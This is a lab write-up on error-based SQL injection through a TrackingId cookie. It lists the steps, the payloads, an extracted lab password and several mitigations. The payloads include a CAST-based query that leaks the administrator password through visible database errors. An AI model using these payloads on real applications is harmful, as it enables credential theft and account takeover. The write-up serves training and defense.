# SQL Injection - Visible Error-Based Extraction

## Vulnerability Name

Visible error-based SQL injection through the TrackingId cookie.

## Description

The application used the `TrackingId` cookie in a backend SQL query. Query results were not shown directly, but malformed injected input produced visible database error messages. By forcing the database to cast the administrator password to an integer, the application leaked the password inside the error output.

## Exploitation Steps

1. Captured the request containing the `TrackingId` cookie in Burp Proxy and sent it to Repeater.
2. Sent malformed SQL to confirm visible database errors.
3. Used an error-based payload that forced the administrator password into a cast error.
4. Shortened the cookie payload where needed to avoid truncation.
5. Logged in as `administrator` and confirmed the lab banner changed to `Solved`.

## Payloads Used

Initial error probe:

```text
TrackingId='
```

Password extraction payload:

```text
TrackingId=' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--
```

Observed extracted password:

```text
ujwoe53hrranipjopmyk
```

## Mitigation Techniques

1. Use parameterized queries for cookie values and all user-controlled input.
2. Treat cookies as untrusted input.
3. Disable verbose database errors in user-facing responses.
4. Log detailed errors server-side only.
5. Store passwords using strong salted hashes so leaked values are not directly reusable.

## Key Learnings

Error-based SQL injection can be used as a data extraction channel. Shorter payloads may be necessary when the vulnerable cookie or parameter truncates long input before it reaches the SQL query.
